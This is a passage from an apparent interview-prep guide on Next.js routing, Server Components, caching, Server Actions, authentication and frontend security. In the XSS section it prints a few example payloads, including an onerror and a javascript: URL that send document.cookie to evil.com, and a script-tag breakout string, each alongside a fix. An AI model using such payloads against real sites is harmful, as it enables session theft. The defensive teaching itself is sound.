 ├── not-found.tsx         rendered by notFound()
 ├── global-error.tsx      catches errors in the root layout
 ├── (marketing)/          route GROUP: organizes files, not part of the URL
 │   └── about/page.tsx    "/about"
 ├── products/
 │   ├── page.tsx          "/products"
 │   └── [id]/             dynamic segment
 │       ├── page.tsx      "/products/42"
 │       └── opengraph-image.tsx   generated social image
 ├── dashboard/
 │   ├── layout.tsx        nested layout (sidebar) shared by all dashboard pages
 │   ├── @analytics/       PARALLEL route slot, rendered alongside page in the layout
 │   └── settings/page.tsx
 ├── (.)photo/[id]/        INTERCEPTING route (open a photo as a modal over the feed)
 └── api/orders/route.ts   Route Handler (an API endpoint: GET/POST functions)
 proxy.ts                  runs before routing (called middleware.ts before Next 16)
```

```
 Render tree for /dashboard/settings:
 <RootLayout>
   <DashboardLayout>                <- stays mounted (keeps state) when moving between dashboard pages
     <ErrorBoundary fallback={error.tsx}>
       <Suspense fallback={loading.tsx}>
         <SettingsPage />
```

## 19.3 A Server Component page

```tsx
// app/products/[id]/page.tsx  (a Server Component: no 'use client')
import { notFound } from 'next/navigation';
import { getProduct, getReviews } from '@/lib/data';   // server-only data access functions
import { AddToCart } from './add-to-cart';             // a Client Component
import { Suspense } from 'react';

// Next 15+: params and searchParams are PROMISES (so Next can start rendering before they're needed)
export default async function ProductPage({ params }: { params: Promise<{ id: string }> }) {
  const { id } = await params;
  const product = await getProduct(id);      // direct DB/API call: no useEffect, no client fetch
  if (!product) notFound();                   // renders not-found.tsx with a 404 status

  return (
    <main>
      <h1>{product.name}</h1>
      <p>{formatINR(product.price)}</p>
      {/* Pass ONLY what the client needs: the id and price, not the whole DB row (Ch 23) */}
      <AddToCart productId={product.id} price={product.price} />
      <Suspense fallback={<ReviewsSkeleton />}>
        {/* Reviews are slow: stream them in later instead of blocking the whole page */}
        <Reviews productId={product.id} />
      </Suspense>
    </main>
  );
}

async function Reviews({ productId }: { productId: string }) {
  const reviews = await getReviews(productId);   // runs in parallel with the rest of the page's streaming
  return <ul>{reviews.map((r) => <li key={r.id}>{r.text}</li>)}</ul>;
}
```

```tsx
// app/products/[id]/add-to-cart.tsx
'use client';                                   // marks this file (and its imports) as client code
import { useState, useTransition } from 'react';
import { addToCart } from '@/app/actions/cart'; // a Server Action (Ch 20)

export function AddToCart({ productId }: { productId: string; price: number }) {
  const [qty, setQty] = useState(1);
  const [isPending, startTransition] = useTransition();
  return (
    <div>
      <input type="number" min={1} max={10} value={qty} onChange={(e) => setQty(Number(e.target.value))} />
      <button disabled={isPending} onClick={() => startTransition(() => addToCart(productId, qty))}>
        {isPending ? 'Adding…' : 'Add to cart'}
      </button>
    </div>
  );
}
```

## 19.4 The `'use client'` boundary: rules that trip everyone

1. **`'use client'` marks a boundary, not a single component.** Everything *imported* by a client file becomes client code too. Put the directive as **low (leafward) in the tree as possible**: make the small interactive button a client component, not the whole page.

2. **Props from Server → Client components must be serializable**: strings, numbers, booleans, null, plain objects/arrays, Dates, Maps/Sets, typed arrays, Promises (which can be `use`d on the client), JSX elements, and **Server Actions**. **Not allowed**: regular functions (event handlers), class instances, Symbols.

```tsx
// ERROR: functions can't be passed from a Server Component to a Client Component
<ClientButton onClick={() => console.log('hi')} />
// OK: a Server Action is a special serializable reference to a server function
<ClientForm action={saveProfile} />
```

3. **A Client Component cannot import a Server Component**, but it **can receive one as `children`** (or another prop). This "donut" pattern is how you keep server content inside interactive wrappers:

```tsx
// app/page.tsx (server)
<Tabs>                       {/* client: needs state for the active tab */}
  <ServerRenderedStats />    {/* server: rendered on the server, passed as children */}
</Tabs>

// tabs.tsx
'use client';
export function Tabs({ children }: { children: React.ReactNode }) {
  const [open, setOpen] = useState(true);
  return <section>{open && children}</section>;   // children is already-rendered server output
}
```

4. **Context providers are client components.** Create a `providers.tsx` with `'use client'`, wrap `{children}` in the root layout. The pages below can still be Server Components (they're passed as children).

5. **Keep server code out of the client**: put `import 'server-only'` at the top of data-access modules. If a client component ever imports it (directly or transitively), **the build fails** instead of leaking DB code or secrets into the bundle.

## 19.5 How RSC is delivered (the RSC payload)

The server renders the component tree into a compact streaming format (the "Flight" payload): the output of Server Components, plus **references** to client components (which chunk to load) and their props. The browser uses it to build the React tree and hydrate client components. On client-side navigation, Next fetches **only the RSC payload** for the new route segment (not full HTML), and layouts that didn't change are kept (and their state preserved).

## 19.6 Navigation in the App Router

- `<Link href="/products/42">` prefetches the route (in production) when the link enters the viewport.
- `useRouter()` (from `next/navigation`) → `router.push`, `router.replace`, `router.refresh()` (re-fetch server components for the current route without losing client state).
- `usePathname()`, `useSearchParams()` are client hooks; `redirect()` and `notFound()` work in server code.
- Navigations are transitions: the old page stays interactive until the new one is ready (or `loading.tsx` shows).

## 19.7 Interview follow-ups

**Q: Server Components vs SSR: aren't they the same?**
No. SSR is *when/where HTML is generated* for any component (including client components, which still hydrate and ship JS). Server Components are a *kind of component* that only ever runs on the server and ships no JS; they can be rendered at build time or request time, and their output is the RSC payload, not just HTML. A page usually uses both: RSCs for data/markup, client components for interactivity, all SSR'd into the initial HTML.

**Q: Can a Server Component use `useState`?**
No. No state, no effects, no event handlers, no browser APIs. It renders once per request/build. For interactivity, render a Client Component.

**Q: How do you put a Server Component inside a Client Component?**
Pass it as `children` or another prop from a Server Component parent. The client component receives already-rendered output; it can't import server components directly.

**Q: Why should `'use client'` go as deep as possible?**
Everything under the boundary (imports) ships to the browser and hydrates. Keeping it at the leaves keeps most of the tree as zero-JS server output.

---

# Chapter 20: Data, Caching & Mutations in Next.js

> Caching in Next.js changed significantly between versions 13/14, 15 and 16. This chapter teaches the **concepts** and shows the **current** model (Next 16 with Cache Components). If your company is on 14, the ideas map over but the defaults differ: in 14, `fetch` was cached by default; in 15, defaults switched to *uncached*; in 16, caching is explicit with `"use cache"`.

## 20.1 The layers of caching (concepts)

```
 Browser
   Router cache (client): RSC payloads of visited/prefetched segments, for instant back/forward
   HTTP cache: static assets (immutable hashed files)
 CDN / Edge
   Cached full HTML + RSC payload for static/prerendered routes
 Next.js server
   Data cache: results of cached fetches / "use cache" functions, shared across requests & users
   Request memoization: the same fetch/call within ONE render pass runs once (React cache())
 Your backend / DB
```

**Request memoization with `cache()`**: within a single request, `getUser(id)` called from the layout, the page and three components runs **once**:

```ts
// lib/data.ts
import 'server-only';
import { cache } from 'react';

export const getCurrentUser = cache(async () => {
  const session = await getSession();          // reads the cookie
  if (!session) return null;
  return db.user.findUnique({ where: { id: session.userId }, select: { id: true, name: true, role: true } });
});
// Call it anywhere in the tree for this request: one DB query. Scope: ONE request only
// (no cross-user leaking), so it's safe for user-specific data.
```

## 20.2 Static vs dynamic rendering

A route is **static** (prerendered at build, served from cache) unless it uses request-time data: `cookies()`, `headers()`, `searchParams`, `connection()`, or uncached data. Then that part must render per request.

With **Cache Components** (Next 16, `cacheComponents: true` in `next.config`), the model is explicit:

- Everything is **dynamic by default** at request time, *unless* you mark it cached with `"use cache"`.
- Dynamic parts must sit inside `<Suspense>` so the static shell can be prerendered and dynamic holes stream in (this is PPR).

```tsx
// app/products/[id]/page.tsx  (Next 16 with cacheComponents enabled)
import { Suspense } from 'react';
import { cacheLife, cacheTag } from 'next/cache';

async function getProductCached(id: string) {
  'use cache';                         // cache this function's result (keyed by its arguments)
  cacheLife('hours');                  // a built-in profile for stale/revalidate/expire times
  cacheTag(`product:${id}`);           // tag it so a mutation can invalidate exactly this entry
  return db.product.findUnique({ where: { id } });
}

export default async function Page({ params }: { params: Promise<{ id: string }> }) {
  const { id } = await params;
  const product = await getProductCached(id);
  return (
    <>
      <ProductInfo product={product} />            {/* cached: part of the static shell */}
      <Suspense fallback={<PriceSkeleton />}>
        <PersonalizedPrice productId={id} />       {/* reads cookies() -> dynamic hole, streamed */}
      </Suspense>
    </>
  );
}
```

> **Security rule for shared caches:** anything cached with `"use cache"` (or the older `unstable_cache` / cached `fetch`) is **shared across all users**. Never cache user-specific data under a key that doesn't include the user, and never read `cookies()`/`headers()` inside a cached function (Next errors on this for good reason). A wrongly cached response that shows user A's orders to user B is a serious data leak (and a DPDP Act problem in India).

## 20.3 Revalidation (invalidation)

```ts
import { revalidatePath, revalidateTag, updateTag } from 'next/cache';

revalidateTag('product:42', 'max');  // Next 16: mark tagged entries stale; next request serves stale
                                     // and refreshes in the background (stale-while-revalidate)
updateTag('product:42');             // Next 16, Server Actions only: expire NOW so the user who
                                     // just edited sees their change immediately (read-your-writes)
revalidatePath('/products');         // invalidate everything rendered for a path
// Time-based: cacheLife('minutes') / older: fetch(url, { next: { revalidate: 60 } })
```

## 20.4 Server Actions (mutations)

A **Server Action** is an async function marked `'use server'` that the client can call. Next turns it into a POST endpoint with an unguessable ID, and handles serialization. Works with `<form action>`, so forms work even before JS loads.

```ts
// app/actions/cart.ts
'use server';
import { z } from 'zod';
import { updateTag } from 'next/cache';
import { getCurrentUser } from '@/lib/data';

const AddToCart = z.object({
  productId: z.string().uuid(),
  qty: z.number().int().min(1).max(10),
});

export async function addToCart(productId: string, qty: number) {
  // 1. AUTHENTICATE: a Server Action is a PUBLIC HTTP endpoint. Anyone can call it with any
  //    arguments, from outside your UI. Never assume "only my button calls this".
  const user = await getCurrentUser();
  if (!user) throw new Error('Unauthorized');

  // 2. VALIDATE: TypeScript types are erased at runtime; arguments come from the network.
  const input = AddToCart.parse({ productId, qty });

  // 3. AUTHORIZE + business rules on the server (stock, max qty, product active...)
  const product = await db.product.findUnique({ where: { id: input.productId } });
  if (!product?.active) throw new Error('Product unavailable');

  // 4. Use SERVER data for prices. Never accept a price from the client.
  await db.cartItem.upsert({
    where: { userId_productId: { userId: user.id, productId: product.id } },
    create: { userId: user.id, productId: product.id, qty: input.qty, unitPrice: product.price },
    update: { qty: { increment: input.qty } },
  });

  updateTag(`cart:${user.id}`);   // refresh this user's cart UI
}
```

Form version with `useActionState` and returned validation errors:

```ts
'use server';
export async function updateProfile(prev: State, formData: FormData): Promise<State> {
  const user = await getCurrentUser();
  if (!user) return { ok: false, message: 'Please sign in again' };
  const parsed = ProfileSchema.safeParse(Object.fromEntries(formData));
  if (!parsed.success) return { ok: false, fieldErrors: parsed.error.flatten().fieldErrors };
  // ONLY update allowed fields (prevents mass assignment: role, isAdmin, credits...)
  await db.user.update({ where: { id: user.id }, data: { name: parsed.data.name, bio: parsed.data.bio } });
  revalidatePath('/settings');
  return { ok: true, message: 'Saved' };
}
```

Facts to mention: Server Actions run **sequentially** per client (one at a time, queued), so they're for mutations, not parallel data fetching; Next has built-in **Origin vs Host checking** for actions (CSRF protection; configure `serverActions.allowedOrigins` behind proxies); unused actions are dead-code-eliminated and IDs are non-deterministic between builds; closed-over variables in inline actions are **encrypted**, but don't rely on that for secrets: don't close over secrets at all.

## 20.5 Route Handlers

For real API endpoints (webhooks, mobile app clients, third parties, file downloads):

```ts
// app/api/webhooks/razorpay/route.ts
import crypto from 'node:crypto';

export async function POST(req: Request) {
  const raw = await req.text();                                  // RAW body needed for the signature
  const signature = req.headers.get('x-razorpay-signature') ?? '';
  const expected = crypto.createHmac('sha256', process.env.RAZORPAY_WEBHOOK_SECRET!).update(raw).digest('hex');
  const a = Buffer.from(signature), b = Buffer.from(expected);
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {   // constant-time compare
    return new Response('invalid signature', { status: 401 });
  }
  const event = JSON.parse(raw);
  await enqueueWebhook(event);   // process async + idempotently (see the backend guide, Ch 20)
  return Response.json({ received: true });
}
```

**Server Action or Route Handler?** Actions for mutations from your own Next.js UI; Route Handlers for public/external APIs, webhooks, non-POST methods, streaming responses, and anything called by non-React clients.

## 20.6 `proxy.ts` (formerly `middleware.ts`)

Runs **before** a request is routed: redirects, rewrites, headers, A/B buckets, locale detection, coarse auth redirects.

```ts
// proxy.ts (Next 16; in 13-15 this file was middleware.ts with `export function middleware`)
import { NextResponse, type NextRequest } from 'next/server';

export function proxy(req: NextRequest) {
  const hasSession = req.cookies.has('session');
  if (req.nextUrl.pathname.startsWith('/dashboard') && !hasSession) {
    const url = new URL('/login', req.url);
    url.searchParams.set('next', req.nextUrl.pathname);   // validated on the login page (open redirect!)
    return NextResponse.redirect(url);
  }
  return NextResponse.next();
}

export const config = { matcher: ['/dashboard/:path*'] };  // run only where needed (it's on every request)
```

> **Don't make the proxy your only auth check.** It's an *optimistic* check (cookie exists). Real authorization must happen where data is read and changed (the Data Access Layer, Server Actions, Route Handlers). Real-world proof: **CVE-2025-29927 (March 2025)** let attackers **skip Next.js middleware entirely** by sending a crafted internal header (`x-middleware-subrequest`). Apps that did auth *only* in middleware exposed their protected pages. Apps that also checked auth in their data layer were safe. Defence in depth.

## 20.7 Interview follow-ups

**Q: What caches exist in a Next.js app?**
Request memoization (per request, `cache()`), the data cache (cross-request results of cached fetches/`"use cache"`), the full-route cache (prerendered HTML/RSC payload), the client router cache, plus CDN and browser HTTP caches. Know how each is invalidated: tags, paths, time-based, `router.refresh()`.

**Q: Are Server Actions secure because the ID is unguessable?**
No. The action ID is visible in the client bundle/network requests. A Server Action is a public POST endpoint: authenticate, authorize, validate input, and rate-limit inside every action.

**Q: How do you invalidate cached data after a mutation?**
Tag cached data (`cacheTag`/fetch tags) and call `revalidateTag`/`updateTag` in the action, or `revalidatePath`. In a client-heavy app, invalidate TanStack Query keys.

**Q: Why shouldn't auth live only in middleware/proxy?**
It's one layer that can be misconfigured or bypassed (matcher gaps, CVE-2025-29927), and it can't see per-resource ownership. Check authorization close to the data (DAL), on every request.

---

# Chapter 21: Authentication & Authorization in Next.js

## 21.1 Where tokens should live

| Option | XSS can steal it? | CSRF risk? | Works with SSR/RSC? | Verdict |
|---|---|---|---|---|
| `localStorage` access token | **Yes** (any injected script reads it) | No | No (server can't see it) | Avoid for sensitive apps |
| Memory (JS variable) access token + httpOnly refresh cookie | Not at rest (lost on reload; refresh restores) | Low (refresh endpoint needs CSRF care) | No | Good for SPAs talking to APIs |
| **httpOnly, Secure, SameSite cookie** (session ID or JWT) | **No** (JS can't read it) | Mitigated by SameSite + Origin checks/CSRF tokens | **Yes** | **Best default for Next.js** |
| BFF pattern: Next server holds tokens, browser only has a session cookie | No | Mitigated as above | Yes | Best for OAuth/third-party tokens |

XSS can still **use** an httpOnly cookie (by making requests from the victim's browser) while the page is open, but it can't **exfiltrate** it for use later from the attacker's machine. That's why XSS prevention (Chapter 23) still matters most.

## 21.2 A session implementation (stateless JWT in an httpOnly cookie)

The full theory of sessions vs JWT, refresh rotation and revocation is in the backend guide (Ch 11, 28, 29). Here is the Next.js wiring:

```ts
// lib/session.ts
import 'server-only';
import { SignJWT, jwtVerify } from 'jose';      // jose works in Node and edge runtimes
import { cookies } from 'next/headers';

const key = new TextEncoder().encode(process.env.SESSION_SECRET);   // >= 32 random bytes, never NEXT_PUBLIC_
const COOKIE = 'session';
const MAX_AGE = 60 * 60 * 24 * 7;   // 7 days

export async function createSession(userId: string, role: string) {
  const token = await new SignJWT({ sub: userId, role })
    .setProtectedHeader({ alg: 'HS256' })
    .setIssuedAt()
    .setExpirationTime('7d')
    .sign(key);
  (await cookies()).set(COOKIE, token, {
    httpOnly: true,                        // JS can't read it -> XSS can't steal it
    secure: process.env.NODE_ENV === 'production',   // HTTPS only
    sameSite: 'lax',                       // not sent on cross-site POSTs -> CSRF protection
    path: '/',
    maxAge: MAX_AGE,
  });
}

export async function readSession() {
  const token = (await cookies()).get(COOKIE)?.value;
  if (!token) return null;
  try {
    const { payload } = await jwtVerify(token, key, { algorithms: ['HS256'] });  // pin the algorithm
    return { userId: payload.sub as string, role: payload.role as string };
  } catch {
    return null;   // expired / tampered: treat as logged out
  }
}

export async function deleteSession() { (await cookies()).delete(COOKIE); }
```

For revocable sessions (logout everywhere, ban a user instantly), store a session ID in the cookie and the session in Redis/DB instead (database sessions), or keep the JWT short-lived with a server-side refresh. Libraries: **Auth.js (NextAuth)**, **Better Auth**, **Clerk**, **Lucia-style** hand-rolled sessions.

## 21.3 The Data Access Layer (DAL): where authorization really happens

```ts
// lib/dal.ts
import 'server-only';
import { cache } from 'react';
import { redirect } from 'next/navigation';
import { readSession } from './session';

// Verify once per request (memoized), redirect if not logged in.
export const verifySession = cache(async () => {
  const session = await readSession();
  if (!session) redirect('/login');
  return session;
});

// DTO: return ONLY safe fields. Never return the whole user row (passwordHash, tokens, PII).
export async function getMyOrders() {
  const { userId } = await verifySession();
  return db.order.findMany({
    where: { userId },        // ownership enforced IN THE QUERY: no IDOR possible
    select: { id: true, total: true, status: true, createdAt: true },
  });
}

export async function getOrder(orderId: string) {
  const { userId, role } = await verifySession();
  const order = await db.order.findUnique({ where: { id: orderId } });
  // Return 404-like null for both "doesn't exist" and "not yours", to avoid leaking existence.
  if (!order || (order.userId !== userId && role !== 'admin')) return null;
  return { id: order.id, total: order.total, status: order.status };
}
```

```
 Layers of auth in a Next.js app:
   proxy.ts           optimistic redirect if no cookie (UX, fast)        <- can be bypassed
   layout/page        verifySession() before rendering protected UI       <- layouts don't re-run on
                                                                            every navigation! don't rely
                                                                            on a layout check alone
   DAL functions      verify + authorize + DTO, on EVERY data access     <- the real security boundary
   Server Actions     verify + authorize + validate, every call          <- public endpoints
   Route Handlers     same                                                <- public endpoints
```

**Why not rely on a layout check?** Because of partial rendering: navigating between pages under the same layout doesn't re-run the layout on the server, and a page or Server Action can be requested without the layout's check. Put the check next to the data.

## 21.4 Login with a Server Action

```ts
'use server';
import { z } from 'zod';
import bcrypt from 'bcryptjs';

const Login = z.object({ email: z.string().email(), password: z.string().min(1).max(200) });

export async function login(prev: unknown, formData: FormData) {
  const parsed = Login.safeParse(Object.fromEntries(formData));
  if (!parsed.success) return { error: 'Invalid email or password' };
  await rateLimit(`login:${parsed.data.email}`);          // brute force protection (backend guide Ch 10)

  const user = await db.user.findUnique({ where: { email: parsed.data.email.toLowerCase() } });
  // Compare even if the user doesn't exist (dummy hash) so timing doesn't reveal valid emails.
  const ok = await bcrypt.compare(parsed.data.password, user?.passwordHash ?? DUMMY_HASH);
  if (!user || !ok) return { error: 'Invalid email or password' };   // same message both ways

  await createSession(user.id, user.role);   // new session on login: prevents session fixation
  redirect('/dashboard');
}
```

## 21.5 Client-side: showing the right UI

```tsx
// Server Component decides what to render; the client never even receives admin UI it shouldn't see.
export default async function Nav() {
  const user = await getCurrentUser();
  return (
    <nav>
      {user ? <UserMenu name={user.name} /> : <Link href="/login">Sign in</Link>}
      {user?.role === 'admin' && <Link href="/admin">Admin</Link>}   {/* UX only; /admin checks again */}
    </nav>
  );
}
```

On logout: delete the session server-side, clear client caches (`queryClient.clear()`, `router.refresh()`), and redirect.

## 21.6 Interview follow-ups

**Q: Where would you store the auth token in a Next.js app and why?**
An httpOnly, Secure, SameSite=Lax cookie: JavaScript can't read it (XSS can't exfiltrate), it's sent automatically to the server so Server Components and actions can authenticate, and SameSite plus Next's Origin check mitigate CSRF.

**Q: Is checking auth in the layout enough?**
No. Layouts may not re-render on navigation, and pages/actions/route handlers are reachable independently. Check in the data access layer and in every action/handler.

**Q: What is a DTO in this context and why?**
A Data Transfer Object: a shaped object with only the fields the UI needs. Prevents leaking sensitive columns into props, which get serialized into the RSC payload and become visible in page source.

---

# Chapter 22: Next.js Performance & SEO

## 22.1 `next/image`

```tsx
import Image from 'next/image';

<Image
  src={product.imageUrl}
  alt={product.name}                 // meaningful alt text: a11y + image SEO
  width={800} height={800}           // intrinsic size -> space reserved (no CLS)
  sizes="(max-width: 768px) 100vw, 50vw"   // lets Next generate & pick the right srcset width
  priority={isAboveTheFold}          // for the LCP image: preloads, no lazy loading (newer versions: preload/fetchPriority)
  placeholder="blur" blurDataURL={product.blurHash}
/>
```

It gives you: automatic resizing, modern formats (WebP/AVIF), lazy loading by default, and responsive `srcset`. Remote images need `images.remotePatterns` in `next.config` (an allowlist, which also prevents your optimizer being abused as an open image proxy).

## 22.2 `next/font`

```tsx
import { Inter, Noto_Sans_Devanagari } from 'next/font/google';
const inter = Inter({ subsets: ['latin'], display: 'swap' });   // self-hosted at build time: no request to Google
// <html className={inter.className}>
```

Fonts are downloaded at build time and self-hosted, with an automatic size-adjusted fallback to minimize CLS.

## 22.3 Metadata and SEO

```tsx
// app/products/[id]/page.tsx
import type { Metadata } from 'next';

export async function generateMetadata({ params }: { params: Promise<{ id: string }> }): Promise<Metadata> {
  const { id } = await params;
  const p = await getProduct(id);     // memoized with the page's own call (no double fetch)
  return {
    title: `${p.name} | Buy online at best price`,
    description: p.shortDescription,
    alternates: { canonical: `https://shop.example.in/products/${p.slug}` },  // avoid duplicate content
    openGraph: { title: p.name, images: [{ url: p.imageUrl, width: 1200, height: 630 }] },
  };
}
```

Also: `app/sitemap.ts` and `app/robots.ts` generate those files; JSON-LD structured data (`Product`, `BreadcrumbList`) in a `<script type="application/ld+json">` for rich results (escape `<` in the JSON to prevent `</script>` injection, Chapter 23); semantic HTML (one `<h1>`, landmarks); fast LCP.

## 22.4 Other performance tools in Next.js

- `next/dynamic` for lazy client components; `<Script strategy="lazyOnload" | "afterInteractive" | "worker">` for third-party scripts.
- `<Link prefetch>` behaviour; avoid prefetching hundreds of links on huge pages.
- `@next/bundle-analyzer` to see what each route ships.
- Move non-interactive libraries (markdown, syntax highlighting, date formatting) into Server Components: zero client JS.
- `loading.tsx` / Suspense for instant navigation feedback and streaming.
- Edge vs Node runtime: edge has lower cold start and is closer to users, but limited APIs (no native Node modules, limited DB drivers). Most apps should keep the Node runtime unless there's a reason.

## 22.5 Interview follow-ups

**Q: How does Next.js help SEO compared to a CRA/Vite SPA?**
Content is in the server-rendered HTML (crawlers and link previews see it immediately), per-route metadata, sitemaps/robots generation, faster LCP from SSR/SSG/streaming, and image/font optimization helping Core Web Vitals (a ranking signal).

**Q: What does the `priority` prop on `next/image` do?**
Marks the image as high priority: it's preloaded and not lazy-loaded. Use it for the LCP image only.

---


# Part E: Frontend Security

# Chapter 23: Frontend Security In Depth

## 23.1 The mindset

1. **The client is hostile territory.** Everything in the browser (JS code, network calls, localStorage, hidden form fields, disabled buttons, route guards) can be read and modified by the user. Security decisions happen on the **server**.
2. **The frontend's job in security** is to (a) not introduce vulnerabilities (mainly XSS), (b) protect the user's session and data in their browser, (c) not leak secrets or data, and (d) deploy defence-in-depth headers (CSP etc.).
3. A single XSS defeats most other defences (CSRF tokens can be read, actions performed as the user, data exfiltrated). So **XSS prevention is priority #1**.

```
 Threat model for a React/Next.js app
   Attacker -> injects script (XSS)           -> steals data, acts as user, keylogs
   Attacker -> tricks user's browser (CSRF)   -> unwanted state-changing request
   Attacker -> frames your site (clickjacking)-> tricks clicks
   Attacker -> abuses redirects              -> phishing via your domain
   Attacker -> reads your bundle              -> finds secrets, hidden endpoints, admin routes
   Attacker -> compromises a dependency       -> malicious code in your bundle (supply chain)
   Attacker -> calls your APIs directly       -> bypasses all client-side checks
```

## 23.2 XSS (Cross-Site Scripting)

XSS = attacker-controlled data gets **executed as code** in your page's origin. Three types:

| Type | Where the payload lives | Example |
|---|---|---|
| **Stored** | In your DB (comment, profile bio, product review) | Bio = `<img src=x onerror=fetch('//evil.com?c='+document.cookie)>` shown to every visitor |
| **Reflected** | In the request (URL param), echoed back by the server | `/search?q=<script>...</script>` rendered into HTML |
| **DOM-based** | Client JS reads a source (`location.hash`, `postMessage`) and writes to a sink (`innerHTML`) without escaping | `el.innerHTML = location.hash.slice(1)` |

### What React protects you from

React **escapes** text by default. `{userInput}` in JSX becomes a text node, never HTML:

```jsx
const bio = '<img src=x onerror=alert(1)>';
<p>{bio}</p>    // renders the literal text "<img src=x onerror=alert(1)>", safe
```

### Where React does NOT protect you (the sinks to audit)

**1. `dangerouslySetInnerHTML`**

```jsx
// VULNERABLE: renders attacker HTML (stored XSS if `comment.html` comes from users)
<div dangerouslySetInnerHTML={{ __html: comment.html }} />

// FIX: sanitize with DOMPurify (allowlist-based HTML sanitizer), ideally ALSO on the server
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(comment.html, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p', 'ul', 'ol', 'li', 'br', 'code', 'pre'],
  ALLOWED_ATTR: ['href', 'title'],
});
<div dangerouslySetInnerHTML={{ __html: clean }} />

// Even better: don't accept HTML. Accept Markdown and render it with a library that
// does NOT allow raw HTML (react-markdown without rehype-raw), or store plain text.
```

**2. `javascript:` URLs in `href`/`src`/`action`**

```jsx
// VULNERABLE: user's "website" field = "javascript:fetch('//evil.com',{method:'POST',body:document.cookie})"
<a href={user.website}>My website</a>
// React 16.9+ WARNS about javascript: URLs and React 19 blocks them in href (replacing them
// with a safe value), but don't rely on that, and it doesn't cover all sinks (e.g. window.open, location).

// FIX: validate the protocol with an allowlist
function safeUrl(input) {
  try {
    const url = new URL(input, window.location.origin);   // resolves relative URLs too
    return ['http:', 'https:', 'mailto:'].includes(url.protocol) ? url.href : '#';
  } catch {
    return '#';   // unparseable
  }
}
<a href={safeUrl(user.website)} target="_blank" rel="noopener noreferrer">My website</a>
// rel="noopener" stops the opened page from controlling yours via window.opener (reverse tabnabbing).
// Modern browsers imply noopener for target=_blank, but keep it explicit for older ones.
```

**3. Direct DOM sinks in refs/effects**: `ref.current.innerHTML = x`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval(x)`, `new Function(x)`, `setTimeout('string')`, `location = userInput`, `window.open(userInput)`, jQuery `$(userInput)`.

**4. Spreading untrusted props**

```jsx
// VULNERABLE: if attrs comes from an API/CMS, it can contain dangerouslySetInnerHTML,
// href: 'javascript:...', or event-ish things for custom elements.
<div {...attrsFromCms} />
// FIX: pick known-safe fields explicitly.
<div className={cms.className} title={cms.title} />
```

**5. Server-side injection into `<script>` tags (SSR/JSON-LD/initial state)**

```jsx
// VULNERABLE: if product.name contains "</script><script>alert(1)</script>", it breaks out
// of the script tag, because the HTML parser sees </script> before JSON.parse ever runs.
<script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(jsonLd) }} />

// FIX: escape '<' (and U+2028/2029) in the serialized JSON
const safeJson = JSON.stringify(jsonLd).replace(/</g, '\\u003c');
<script type="application/ld+json" dangerouslySetInnerHTML={{ __html: safeJson }} />
// (Libraries like serialize-javascript do this for initial-state injection.)
```

**6. Third-party libraries that render HTML**: markdown renderers with HTML enabled, rich-text editors, charting tooltips with HTML formatters, map popups. Read their docs for "sanitize" options.

**7. Template injection in other frameworks/server templates** (`v-html`, Angular `bypassSecurityTrust*`, server-side EJS `<%-`): same idea, different names.

### Trusted Types (defence in depth for DOM XSS)

A browser feature (Chromium) enforced via CSP: `require-trusted-types-for 'script'` makes dangerous sinks like `innerHTML` **throw** unless given a `TrustedHTML` object created by an approved policy (e.g. one that runs DOMPurify). It turns "remember to sanitize" into "can't forget".

## 23.3 Content Security Policy (CSP)

CSP is an HTTP header telling the browser **which scripts/styles/connections are allowed**. If XSS happens anyway, a strict CSP stops the injected script from running or from sending data out.

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-r4nd0m' 'strict-dynamic';   # only scripts with this request's nonce (and what they load)
  style-src 'self' 'nonce-r4nd0m';
  img-src 'self' data: https://cdn.example.in;
  connect-src 'self' https://api.example.in;            # where fetch/XHR/WebSocket may go (limits exfiltration)
  frame-ancestors 'none';                               # nobody may iframe us (clickjacking)
  base-uri 'none';                                      # stop <base> tag hijacking relative URLs
  form-action 'self';
  object-src 'none';
  upgrade-insecure-requests;
```

- Avoid `'unsafe-inline'` and `'unsafe-eval'` in `script-src`: they largely defeat the point.
- **Nonce-based CSP**: the server generates a random nonce per request and adds it to the header and to every legit `<script nonce="...">`. Injected scripts don't know the nonce.
- Roll out with **`Content-Security-Policy-Report-Only`** + a `report-to` endpoint first, fix violations, then enforce.

### CSP with nonces in Next.js

```ts
// proxy.ts (middleware.ts before Next 16)
import { NextResponse, type NextRequest } from 'next/server';

export function proxy(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');   // new random nonce per request
  const isDev = process.env.NODE_ENV !== 'production';
  const csp = [
    `default-src 'self'`,
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'${isDev ? " 'unsafe-eval'" : ''}`,  // dev needs eval for HMR
    `style-src 'self' 'nonce-${nonce}'`,
    `img-src 'self' blob: data:`,
    `connect-src 'self'`,
    `object-src 'none'`, `base-uri 'self'`, `form-action 'self'`, `frame-ancestors 'none'`,
    `upgrade-insecure-requests`,
  ].join('; ');

  const requestHeaders = new Headers(request.headers);
  requestHeaders.set('x-nonce', nonce);          // Next reads this and applies the nonce to its own scripts
  requestHeaders.set('Content-Security-Policy', csp);
  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set('Content-Security-Policy', csp);
  return response;
}
// Read the nonce in a Server Component with (await headers()).get('x-nonce') to pass to <Script nonce>.
// Trade-off: nonces require DYNAMIC rendering (a new nonce per request), so pages can't be fully static.
```

## 23.4 Other security headers

| Header | Value | Protects against |
|---|---|---|
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | SSL stripping / downgrade to HTTP |
| `X-Content-Type-Options` | `nosniff` | Browser treating a JSON/upload as executable script |
| `X-Frame-Options` / CSP `frame-ancestors` | `DENY` / `'none'` | Clickjacking |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Leaking full URLs (with tokens/IDs) to other sites |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | Third-party/injected code using powerful APIs |
| `Cross-Origin-Opener-Policy` | `same-origin` | Cross-window attacks (and enables cross-origin isolation) |

In Next.js, set static headers in `next.config` `headers()`; dynamic ones (nonce CSP) in the proxy.

## 23.5 Token storage and session security

Covered in Chapter 21.1. Summary for interviews:

